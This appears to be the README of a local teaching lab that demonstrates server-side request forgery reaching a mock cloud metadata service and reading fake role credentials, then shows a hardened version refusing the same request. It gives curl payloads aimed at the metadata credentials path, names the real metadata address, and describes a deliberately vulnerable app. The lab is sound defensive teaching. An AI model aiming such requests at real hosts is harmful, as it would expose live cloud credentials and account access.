# Lab: SSRF → Cloud Metadata → (fake) Role Credentials

Backs **[Cloud-Metadata-and-SSRF.md](../../Cloud-Metadata-and-SSRF.md)**. Reproduces the Capital One
(2019) *shape* — an app-side SSRF reaching the instance metadata service and reading the role's
credentials — **entirely locally, with fake creds**. Nothing touches a real cloud.

> ⚠️ Local lab only. The "metadata service" is a mock on `127.0.0.1:8169` serving obviously-fake
> `FAKE-AKIA-…` / `CANARY-…` strings. No AWS/Azure/GCP calls, no real secrets.

---

## Files

| File | Role |
|---|---|
| `mock_imds.py` | Local mock of the metadata endpoint; serves FAKE role creds |
| `vulnerable_app.py` | ❌ Toy app with an SSRF `/fetch?url=` (no destination validation) |
| `fixed_app.py` | ✅ Same feature, hardened (allow-list + reject link-local/private/loopback) |
| `attack.sh` | Drives the SSRF to read the fake creds, then shows the fix refusing |

Requires: `pip install flask requests`

---

## Run it

```bash
python3 mock_imds.py          # terminal 1  → http://127.0.0.1:8169 (FAKE creds)
python3 vulnerable_app.py     # terminal 2  → http://127.0.0.1:8000 (vulnerable)
./attack.sh                   # terminal 3
```

## Prove it

```bash
# list the role via the app's SSRF, then read its (fake) credentials:
curl "http://127.0.0.1:8000/fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/"
curl "http://127.0.0.1:8000/fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/lab-demo-role"
# => FAKE-AKIA-LAB-EXAMPLE + CANARY secret.  EVIDENCE: VERIFIED (locally).
```

In a real environment the metadata IP is `169.254.169.254` and those would be **live instance-role
credentials** → cloud account access. That's the whole chain in one page.

## Fix it

```bash
python3 fixed_app.py          # port 8001
curl "http://127.0.0.1:8001/fetch?url=http://127.0.0.1:8169/latest/meta-data/iam/security-credentials/"
# => "refused: destination not allowed"
```

The app-side fix (allow-list + block link-local/private/loopback) kills the SSRF reach. On real infra,
pair it with the **cloud-side** controls: enforce **IMDSv2** (session token) + hop limit 1, and scope
the instance role to least privilege so even a reachable token is nearly worthless. Breaking **either**
edge collapses the chain — see the page.
